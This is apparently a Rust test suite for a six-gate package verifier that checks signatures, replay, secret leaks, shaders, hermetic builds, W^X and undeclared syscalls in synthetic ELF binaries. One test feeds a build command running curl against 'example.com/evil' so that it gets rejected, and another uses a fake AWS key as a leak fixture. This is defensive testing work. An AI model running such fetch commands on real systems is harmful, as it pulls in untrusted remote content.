use std::collections::BTreeMap;

use dinopkg_core::{
    DpkArchive, DpkBuilder, PackageManifest, PackageSignatureEnvelope, SigningKey,
    canonical_log_leaf_payload, generate_keypair, key_id_from_pubkey,
};
use dinopkg_verifier::{
    BuildSpec, DiagnosticSeverity, GateEvent, SubmissionInput, SubmissionPayload, VecSink,
    VerificationPipeline, VerifierConfig, now_ms, sign_submission,
};
use semver::Version;

const VALID_LOOM_SHADER: &str = r#"
module test.demo_shader;

@kernel(targets = ["gfx1151", "apple-m5-max-gpu", "adreno_830", "gm20b", "cpu"])
fn vec_add(a: global *const u32, b: global *const u32, out: global *mut u32, len: u32) {
    let tid = @loom.global_id_x();
    if tid < len {
        out[tid] = a[tid] + b[tid];
    }
}
"#;

const CLEAN_RUST_SRC: &str = r#"
pub fn run_widget(v: u32) -> u32 {
    v.saturating_add(1)
}
"#;

fn build_synthetic_elf64(
    e_machine: u16,
    rx_flags: u32,
    code: &[u8],
    rodata: &[u8],
    override_entry: Option<u64>,
) -> Vec<u8> {
    let phoff = 64usize;
    let code_vaddr = 0x40_0000u64;
    let code_off = 256usize;
    let code_len = code.len().max(16);
    let data_off = code_off + code_len;
    let data_len = rodata.len().max(16);
    let shoff = data_off + data_len;
    let shnum = 3usize; // null, .text, .rodata
    let mut buf = vec![0u8; shoff + shnum * 64 + 32];

    // ELF64 Header
    buf[0..4].copy_from_slice(&[0x7F, b'E', b'L', b'F']);
    buf[4] = 2; // ELFCLASS64
    buf[5] = 1; // ELFDATA2LSB
    buf[6] = 1; // EV_CURRENT
    buf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    buf[18..20].copy_from_slice(&e_machine.to_le_bytes());
    buf[20..24].copy_from_slice(&1u32.to_le_bytes());
    let entry = override_entry.unwrap_or(code_vaddr);
    buf[24..32].copy_from_slice(&entry.to_le_bytes());
    buf[32..40].copy_from_slice(&(phoff as u64).to_le_bytes());
    buf[40..48].copy_from_slice(&(shoff as u64).to_le_bytes());
    buf[52..54].copy_from_slice(&64u16.to_le_bytes());
    buf[54..56].copy_from_slice(&56u16.to_le_bytes());
    buf[56..58].copy_from_slice(&2u16.to_le_bytes());
    buf[58..60].copy_from_slice(&64u16.to_le_bytes());
    buf[60..62].copy_from_slice(&(shnum as u16).to_le_bytes());

    // PHDR 0: PT_LOAD (code)
    let p0 = phoff;
    buf[p0..p0 + 4].copy_from_slice(&1u32.to_le_bytes()); // PT_LOAD
    buf[p0 + 4..p0 + 8].copy_from_slice(&rx_flags.to_le_bytes());
    buf[p0 + 8..p0 + 16].copy_from_slice(&(code_off as u64).to_le_bytes());
    buf[p0 + 16..p0 + 24].copy_from_slice(&code_vaddr.to_le_bytes());
    buf[p0 + 24..p0 + 32].copy_from_slice(&code_vaddr.to_le_bytes());
    buf[p0 + 32..p0 + 40].copy_from_slice(&(code_len as u64).to_le_bytes());
    buf[p0 + 40..p0 + 48].copy_from_slice(&(code_len as u64).to_le_bytes());

    // PHDR 1: PT_LOAD (rodata, PF_R = 4)
    let p1 = phoff + 56;
    buf[p1..p1 + 4].copy_from_slice(&1u32.to_le_bytes());
    buf[p1 + 4..p1 + 8].copy_from_slice(&4u32.to_le_bytes());
    buf[p1 + 8..p1 + 16].copy_from_slice(&(data_off as u64).to_le_bytes());
    buf[p1 + 16..p1 + 24].copy_from_slice(&(code_vaddr + 0x1000).to_le_bytes());
    buf[p1 + 24..p1 + 32].copy_from_slice(&(code_vaddr + 0x1000).to_le_bytes());
    buf[p1 + 32..p1 + 40].copy_from_slice(&(data_len as u64).to_le_bytes());
    buf[p1 + 40..p1 + 48].copy_from_slice(&(data_len as u64).to_le_bytes());

    // SHDR 1 (.text)
    let s1 = shoff + 64;
    buf[s1 + 4..s1 + 8].copy_from_slice(&1u32.to_le_bytes()); // SHT_PROGBITS
    let sh_flags: u64 = if (rx_flags & 2) != 0 { 0x2 | 0x1 | 0x4 } else { 0x2 | 0x4 };
    buf[s1 + 8..s1 + 16].copy_from_slice(&sh_flags.to_le_bytes());
    buf[s1 + 16..s1 + 24].copy_from_slice(&code_vaddr.to_le_bytes());
    buf[s1 + 24..s1 + 32].copy_from_slice(&(code_off as u64).to_le_bytes());
    buf[s1 + 32..s1 + 40].copy_from_slice(&(code_len as u64).to_le_bytes());

    buf[code_off..code_off + code.len()].copy_from_slice(code);
    buf[data_off..data_off + rodata.len()].copy_from_slice(rodata);
    buf
}

fn x86_fs_open_and_debug_code() -> Vec<u8> {
    // 1) mov eax, 48 (FsOpen); syscall
    // 2) xor eax, eax (DebugWrite); syscall
    vec![
        0xB8, 48, 0, 0, 0, 0x0F, 0x05,
        0x31, 0xC0, 0x0F, 0x05,
    ]
}

fn x86_net_connect_code() -> Vec<u8> {
    // mov eax, 86 (NetSocket); syscall; mov eax, 87 (NetConnect); syscall
    vec![
        0xB8, 86, 0, 0, 0, 0x0F, 0x05,
        0xB8, 87, 0, 0, 0, 0x0F, 0x05,
    ]
}

fn aarch64_device_ioctl_code() -> Vec<u8> {
    // movz w8, #132 (FsIoctl); svc #0
    let mut code = Vec::new();
    code.extend_from_slice(&(0x5280_0008u32 | (132 << 5)).to_le_bytes());
    code.extend_from_slice(&0xD400_0001u32.to_le_bytes());
    code
}

fn base_manifest_toml(version: &str, arch: &str, perms: &str) -> String {
    format!(
        r#"name = "demo-app"
version = "{version}"
arch = "{arch}"
abi_version = 1
license = "MIT"
description = "DinoForgeOS sample verified app"
publisher_id = "acme-studio"

{perms}

[[loom_shaders]]
name = "vec_add"
source = "shaders/vec_add.loom"
stage = "compute"
entry = "vec_add"

[[entrypoints]]
id = "main"
name = "Demo App"
exec = "bin/demo-app"
"#
    )
}

fn make_signed_bundle_submission(
    sub_id: &str,
    version: &str,
    arch: &str,
    manifest_toml: &str,
    extra_files: Vec<(&str, Vec<u8>)>,
    pub_sk: &SigningKey,
    nonce: &str,
    prior_dpk: Option<Vec<u8>>,
    prior_version: Option<Version>,
) -> SubmissionInput {
    let mut files = BTreeMap::new();
    files.insert("Package.toml".to_owned(), manifest_toml.as_bytes().to_vec());
    for (k, v) in extra_files {
        files.insert(k.to_owned(), v);
    }

    let payload = SubmissionPayload::SourceBundle { files, build: None };
    let manifest = PackageManifest::parse_toml(manifest_toml).unwrap_or_else(|_| {
        // Fallback minimal manifest when intentionally testing invalid Package.toml parsing in Gate 1.
        PackageManifest::parse_toml(&base_manifest_toml(version, arch, "")).unwrap()
    });
    let ts = now_ms();
    let sig = sign_submission(&manifest, &payload, nonce, ts, pub_sk).unwrap();

    SubmissionInput {
        submission_id: sub_id.to_owned(),
        package_name: "demo-app".to_owned(),
        version: version.to_owned(),
        arch: arch.to_owned(),
        publisher_id: "acme-studio".to_owned(),
        payload,
        publisher_pubkey: pub_sk.verifying_key().to_bytes(),
        publisher_signature: sig,
        package_envelope: None,
        nonce: nonce.to_owned(),
        timestamp_ms: ts,
        prior_dpk,
        prior_version,
        output_dir: None,
    }
}

#[test]
fn full_six_gate_passing_submission_with_delta_merkle_and_countersign() {
    let (pub_sk, pub_vk) = generate_keypair().expect("publisher keypair");
    let (reg_sk, reg_vk) = generate_keypair().expect("registry keypair");
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk.clone());

    let perms = r#"
[permissions.fs]
read_paths = ["/data/demo"]
"#;

    // Build prior 1.0.0 .dpk archive to test monotonic version + chunked zstd delta in Gate 3.
    let prior_toml = base_manifest_toml("1.0.0", "x86_64", perms);
    let prior_manifest = PackageManifest::parse_toml(&prior_toml).unwrap();
    let elf = build_synthetic_elf64(62, 1 | 4, &x86_fs_open_and_debug_code(), b"ok\0", None);
    let mut prior_builder = DpkBuilder::new(prior_manifest).unwrap();
    prior_builder
        .add_file("bin/demo-app", 0o755, true, elf.clone())
        .unwrap();
    prior_builder
        .add_file("shaders/vec_add.loom", 0o644, false, VALID_LOOM_SHADER.as_bytes().to_vec())
        .unwrap();
    let prior_dpk = prior_builder.build().unwrap().to_dpk_bytes().unwrap();

    // Submit 1.1.0 as pre-packaged .dpk with dual-signature envelope ready for Gate 6 counter-sign!
    let new_toml = base_manifest_toml("1.1.0", "x86_64", perms);
    let new_manifest = PackageManifest::parse_toml(&new_toml).unwrap();
    let mut new_builder = DpkBuilder::new(new_manifest.clone()).unwrap();
    new_builder
        .add_file("bin/demo-app", 0o755, true, elf)
        .unwrap();
    new_builder
        .add_file("src/lib.rs", 0o644, false, CLEAN_RUST_SRC.as_bytes().to_vec())
        .unwrap();
    new_builder
        .add_file("shaders/vec_add.loom", 0o644, false, VALID_LOOM_SHADER.as_bytes().to_vec())
        .unwrap();
    let new_archive = new_builder.build().unwrap();
    let new_dpk = new_archive.to_dpk_bytes().unwrap();

    let pub_key_id = key_id_from_pubkey(&pub_vk.to_bytes());
    let envelope = PackageSignatureEnvelope::sign_publisher(
        &new_manifest,
        new_archive.archive_blake3,
        &pub_key_id,
        &pub_sk,
    )
    .unwrap();

    let payload = SubmissionPayload::DpkBytes(new_dpk);
    let nonce = "nonce-pass-001";
    let ts = now_ms();
    let sub_sig = sign_submission(&new_manifest, &payload, nonce, ts, &pub_sk).unwrap();

    let input = SubmissionInput {
        submission_id: "sub-pass-1".to_owned(),
        package_name: "demo-app".to_owned(),
        version: "1.1.0".to_owned(),
        arch: "x86_64".to_owned(),
        publisher_id: "acme-studio".to_owned(),
        payload,
        publisher_pubkey: pub_vk.to_bytes(),
        publisher_signature: sub_sig,
        package_envelope: Some(envelope),
        nonce: nonce.to_owned(),
        timestamp_ms: ts,
        prior_dpk: Some(prior_dpk),
        prior_version: Some(Version::new(1, 0, 0)),
        output_dir: None,
    };

    let sink = VecSink::new();
    let outcome = pipeline.verify(input, &sink);
    assert!(outcome.accepted, "expected acceptance, got {:?}", outcome.diagnostics);
    assert_eq!(outcome.final_gate, 6);
    assert!(outcome.dpk_bytes.is_some());
    assert!(outcome.delta_bytes.is_some());

    // Verify all 6 gates streamed Started and Passed events.
    let events = sink.snapshot();
    for g in 1..=6u8 {
        assert!(
            events.iter().any(|e| matches!(e, GateEvent::Started { gate, .. } if *gate == g)),
            "missing Started event for gate {g}"
        );
        assert!(
            events.iter().any(|e| matches!(e, GateEvent::Passed { gate, .. } if *gate == g)),
            "missing Passed event for gate {g}"
        );
    }

    // Verify multi-ISA loomc ran for RDNA, Apple AGX, Adreno, Maxwell, and CPU.
    for isa_label in ["RDNA", "Apple AGX", "Adreno", "Maxwell", "CPU"] {
        assert!(
            events.iter().any(|e| matches!(e, GateEvent::Log { gate: 2, message, .. } if message.contains(isa_label))),
            "missing Gate 2 loomc log for target family {isa_label}"
        );
    }

    // Verify Gate 6 dual counter-signature + Merkle proof + Checkpoint.
    let verified_dpk = DpkArchive::from_dpk_bytes(outcome.dpk_bytes.as_ref().unwrap()).unwrap();
    let signed_env = outcome.signed_envelope.as_ref().unwrap();
    signed_env
        .verify_dual(
            &verified_dpk.manifest,
            &verified_dpk.archive_blake3,
            &pub_vk.to_bytes(),
            &reg_vk.to_bytes(),
        )
        .expect("dual Ed25519 signature verification must pass");

    let checkpoint = outcome.checkpoint.as_ref().unwrap();
    checkpoint
        .verify(&reg_vk.to_bytes())
        .expect("checkpoint Ed25519 signature must pass");

    let leaf_payload = canonical_log_leaf_payload(
        &verified_dpk.manifest,
        &verified_dpk.manifest_blake3,
        &verified_dpk.archive_blake3,
        &pub_key_id,
        &pub_vk.to_bytes(),
    )
    .unwrap();
    outcome
        .merkle_proof
        .as_ref()
        .unwrap()
        .verify_inclusion(&leaf_payload, &checkpoint.root_hash)
        .expect("Merkle inclusion proof must verify against signed checkpoint root");
}

#[test]
fn gate1_rejects_bad_ed25519_signature_and_replay() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml = base_manifest_toml("1.0.0", "x86_64", "");
    let elf = build_synthetic_elf64(62, 1 | 4, &[0x31, 0xC0, 0x0F, 0x05], b"ok\0", None);

    // 1. Corrupt signature byte.
    let mut bad_sig_input = make_signed_bundle_submission(
        "sub-bad-sig",
        "1.0.0",
        "x86_64",
        &toml,
        vec![
            ("bin/demo-app", elf.clone()),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-bad-sig",
        None,
        None,
    );
    bad_sig_input.publisher_signature[0] ^= 0xFF;

    let sink = VecSink::new();
    let outcome = pipeline.verify(bad_sig_input, &sink);
    assert!(!outcome.accepted);
    assert_eq!(outcome.final_gate, 1);
    assert!(
        outcome
            .diagnostics
            .iter()
            .any(|d| d.code == "G1_BAD_SIGNATURE" && d.severity == DiagnosticSeverity::Error)
    );

    // 2. Replay attack reusing the same nonce (even after valid first submission).
    let valid_input = make_signed_bundle_submission(
        "sub-replay-1",
        "1.0.0",
        "x86_64",
        &toml,
        vec![
            ("bin/demo-app", elf.clone()),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-reused-1",
        None,
        None,
    );
    let mut replay_input = valid_input.clone();
    replay_input.submission_id = "sub-replay-2".to_owned();

    assert!(pipeline.verify(valid_input, &VecSink::new()).accepted);
    let replay_out = pipeline.verify(replay_input, &VecSink::new());
    assert!(!replay_out.accepted);
    assert_eq!(replay_out.final_gate, 1);
    assert!(
        replay_out
            .diagnostics
            .iter()
            .any(|d| d.code == "G1_REPLAY_DETECTED")
    );
}

#[test]
fn gate2_rejects_sast_secret_leak_with_exact_file_line() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml = base_manifest_toml("1.0.0", "x86_64", "");
    let elf = build_synthetic_elf64(62, 1 | 4, &[0x31, 0xC0, 0x0F, 0x05], b"ok\0", None);
    let leaky_src = "fn init() {\n    let x = 1;\n    let aws_key = \"AKIAIOSFODNN7EXAMPLE\";\n}\n";

    let input = make_signed_bundle_submission(
        "sub-sast-leak",
        "1.0.0",
        "x86_64",
        &toml,
        vec![
            ("bin/demo-app", elf),
            ("src/config.rs", leaky_src.as_bytes().to_vec()),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-sast-1",
        None,
        None,
    );

    let sink = VecSink::new();
    let outcome = pipeline.verify(input, &sink);
    assert!(!outcome.accepted);
    assert_eq!(outcome.final_gate, 2);
    assert!(outcome.diagnostics.iter().any(|d| {
        d.gate == 2
            && d.file == "src/config.rs"
            && d.line == 3
            && d.code == "G2_SECRET_LEAK"
            && d.severity == DiagnosticSeverity::Error
    }));
}

#[test]
fn gate2_rejects_invalid_loom_shader() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml = base_manifest_toml("1.0.0", "x86_64", "");
    let elf = build_synthetic_elf64(62, 1 | 4, &[0x31, 0xC0, 0x0F, 0x05], b"ok\0", None);
    let broken_loom = "module bad.shader;\n@kernel(targets = [\"gfx1151\"])\nfn vec_add(a: global *mut u32) {\n    let missing_semi = 42\n}\n";

    let input = make_signed_bundle_submission(
        "sub-bad-loom",
        "1.0.0",
        "x86_64",
        &toml,
        vec![
            ("bin/demo-app", elf),
            ("shaders/vec_add.loom", broken_loom.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-loom-1",
        None,
        None,
    );

    let sink = VecSink::new();
    let outcome = pipeline.verify(input, &sink);
    assert!(!outcome.accepted);
    assert_eq!(outcome.final_gate, 2);
    assert!(outcome.diagnostics.iter().any(|d| {
        d.gate == 2
            && d.file == "shaders/vec_add.loom"
            && d.line == 4
            && d.code == "G2_LOOM_PARSE_ERROR"
    }));
}

#[test]
fn gate3_hermetic_build_strips_env_and_rejects_network_tools() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml = base_manifest_toml("1.0.0", "x86_64", "");
    let elf = build_synthetic_elf64(62, 1 | 4, &[0x31, 0xC0, 0x0F, 0x05], b"ok\0", None);

    // 1. Forbidden network tool (`curl`) must be rejected by Gate 3.
    let mut files = BTreeMap::new();
    files.insert("Package.toml".to_owned(), toml.as_bytes().to_vec());
    files.insert("bin/demo-app".to_owned(), elf.clone());
    files.insert("shaders/vec_add.loom".to_owned(), VALID_LOOM_SHADER.as_bytes().to_vec());

    let manifest = PackageManifest::parse_toml(&toml).unwrap();
    let payload_bad = SubmissionPayload::SourceBundle {
        files: files.clone(),
        build: Some(BuildSpec::Command {
            program: "curl".to_owned(),
            args: vec!["https://example.com/evil".to_owned()],
            target_archs: vec![],
            artifact_paths: vec![],
        }),
    };
    let ts = now_ms();
    let sig_bad = sign_submission(&manifest, &payload_bad, "nonce-g3-curl", ts, &pub_sk).unwrap();
    let bad_outcome = pipeline.verify(
        SubmissionInput {
            submission_id: "sub-g3-curl".to_owned(),
            package_name: "demo-app".to_owned(),
            version: "1.0.0".to_owned(),
            arch: "x86_64".to_owned(),
            publisher_id: "acme-studio".to_owned(),
            payload: payload_bad,
            publisher_pubkey: pub_sk.verifying_key().to_bytes(),
            publisher_signature: sig_bad,
            package_envelope: None,
            nonce: "nonce-g3-curl".to_owned(),
            timestamp_ms: ts,
            prior_dpk: None,
            prior_version: None,
            output_dir: None,
        },
        &VecSink::new(),
    );
    assert!(!bad_outcome.accepted);
    assert_eq!(bad_outcome.final_gate, 3);
    assert!(
        bad_outcome
            .diagnostics
            .iter()
            .any(|d| d.code == "G3_FORBIDDEN_NET_TOOL")
    );

    // 2. Valid hermetic `env -i` check using `/usr/bin/env` passes all 6 gates.
    if std::path::Path::new("/usr/bin/env").exists() {
        let payload_ok = SubmissionPayload::SourceBundle {
            files,
            build: Some(BuildSpec::Command {
                program: "/usr/bin/env".to_owned(),
                args: vec![],
                target_archs: vec![],
                artifact_paths: vec!["bin/demo-app".to_owned()],
            }),
        };
        let sig_ok = sign_submission(&manifest, &payload_ok, "nonce-g3-env", ts, &pub_sk).unwrap();
        let ok_outcome = pipeline.verify(
            SubmissionInput {
                submission_id: "sub-g3-env".to_owned(),
                package_name: "demo-app".to_owned(),
                version: "1.0.0".to_owned(),
                arch: "x86_64".to_owned(),
                publisher_id: "acme-studio".to_owned(),
                payload: payload_ok,
                publisher_pubkey: pub_sk.verifying_key().to_bytes(),
                publisher_signature: sig_ok,
                package_envelope: None,
                nonce: "nonce-g3-env".to_owned(),
                timestamp_ms: ts,
                prior_dpk: None,
                prior_version: None,
                output_dir: None,
            },
            &VecSink::new(),
        );
        assert!(ok_outcome.accepted, "expected hermetic build pass: {:?}", ok_outcome.diagnostics);
    }
}

#[test]
fn gate4_hard_rejects_wx_violation_and_undeclared_capabilities() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml_no_perms = base_manifest_toml("1.0.0", "x86_64", "");

    // 1. W^X violation: PF_R | PF_W | PF_X (flags = 7) must hard-reject in Gate 4.
    let wx_elf = build_synthetic_elf64(62, 1 | 2 | 4, &[0x31, 0xC0, 0x0F, 0x05], b"ok\0", None);
    let wx_input = make_signed_bundle_submission(
        "sub-g4-wx",
        "1.0.0",
        "x86_64",
        &toml_no_perms,
        vec![
            ("bin/demo-app", wx_elf),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-g4-wx",
        None,
        None,
    );
    let wx_out = pipeline.verify(wx_input, &VecSink::new());
    assert!(!wx_out.accepted);
    assert_eq!(wx_out.final_gate, 4);
    assert!(
        wx_out
            .diagnostics
            .iter()
            .any(|d| d.code == "G4_WX_VIOLATION" && d.file.contains("bin/demo-app"))
    );

    // 2. Undeclared NetSocket + NetConnect capability mismatch caught by elf_audit!
    let net_elf = build_synthetic_elf64(62, 1 | 4, &x86_net_connect_code(), b"ok\0", None);
    let net_input = make_signed_bundle_submission(
        "sub-g4-net",
        "1.0.0",
        "x86_64",
        &toml_no_perms,
        vec![
            ("bin/demo-app", net_elf),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-g4-net",
        None,
        None,
    );
    let net_out = pipeline.verify(net_input, &VecSink::new());
    assert!(!net_out.accepted);
    assert_eq!(net_out.final_gate, 4);
    assert!(net_out.diagnostics.iter().any(|d| {
        d.code == "G4_CAP_MISMATCH_NET"
            && d.file == "bin/demo-app:.text"
            && d.message.contains("NetSocket")
            && d.message.contains("NetConnect")
    }));

    // 3. Undeclared FsOpen capability mismatch caught by elf_audit!
    let fs_elf = build_synthetic_elf64(62, 1 | 4, &x86_fs_open_and_debug_code(), b"ok\0", None);
    let fs_input = make_signed_bundle_submission(
        "sub-g4-fs",
        "1.0.0",
        "x86_64",
        &toml_no_perms,
        vec![
            ("bin/demo-app", fs_elf),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-g4-fs",
        None,
        None,
    );
    let fs_out = pipeline.verify(fs_input, &VecSink::new());
    assert!(!fs_out.accepted);
    assert_eq!(fs_out.final_gate, 4);
    assert!(fs_out.diagnostics.iter().any(|d| {
        d.code == "G4_CAP_MISMATCH_FS"
            && d.file == "bin/demo-app:.text"
            && d.message.contains("FsOpen")
    }));

    // 4. Undeclared DeviceIoctl (FsIoctl = 132 on aarch64) capability mismatch!
    let toml_arm64_no_dev = base_manifest_toml("1.0.0", "aarch64", "");
    let ioctl_elf = build_synthetic_elf64(183, 1 | 4, &aarch64_device_ioctl_code(), b"ok\0", None);
    let ioctl_input = make_signed_bundle_submission(
        "sub-g4-ioctl",
        "1.0.0",
        "aarch64",
        &toml_arm64_no_dev,
        vec![
            ("bin/demo-app", ioctl_elf),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-g4-ioctl",
        None,
        None,
    );
    let ioctl_out = pipeline.verify(ioctl_input, &VecSink::new());
    assert!(!ioctl_out.accepted);
    assert_eq!(ioctl_out.final_gate, 4);
    assert!(ioctl_out.diagnostics.iter().any(|d| {
        d.code == "G4_CAP_MISMATCH_DEVICE_IOCTL"
            && d.file == "bin/demo-app:.text"
            && d.message.contains("DeviceIoctl")
    }));
}

#[test]
fn gate5_rejects_bad_elf_entrypoint_or_forbidden_write_path() {
    let (pub_sk, _) = generate_keypair().unwrap();
    let (reg_sk, _) = generate_keypair().unwrap();
    let pipeline = VerificationPipeline::new(VerifierConfig::default(), reg_sk);

    let toml = base_manifest_toml("1.0.0", "x86_64", "");
    // Valid W^X & DebugWrite-only code, but e_entry points outside executable PT_LOAD segment!
    let bad_entry_elf = build_synthetic_elf64(
        62,
        1 | 4,
        &[0x31, 0xC0, 0x0F, 0x05],
        b"ok\0",
        Some(0xDEAD_BEEF),
    );
    let input = make_signed_bundle_submission(
        "sub-g5-entry",
        "1.0.0",
        "x86_64",
        &toml,
        vec![
            ("bin/demo-app", bad_entry_elf),
            ("shaders/vec_add.loom", VALID_LOOM_SHADER.as_bytes().to_vec()),
        ],
        &pub_sk,
        "nonce-g5-entry",
        None,
        None,
    );
    let out = pipeline.verify(input, &VecSink::new());
    assert!(!out.accepted);
    assert_eq!(out.final_gate, 5);
    assert!(
        out.diagnostics
            .iter()
            .any(|d| d.code == "G5_INVALID_ENTRY_POINT")
    );
}
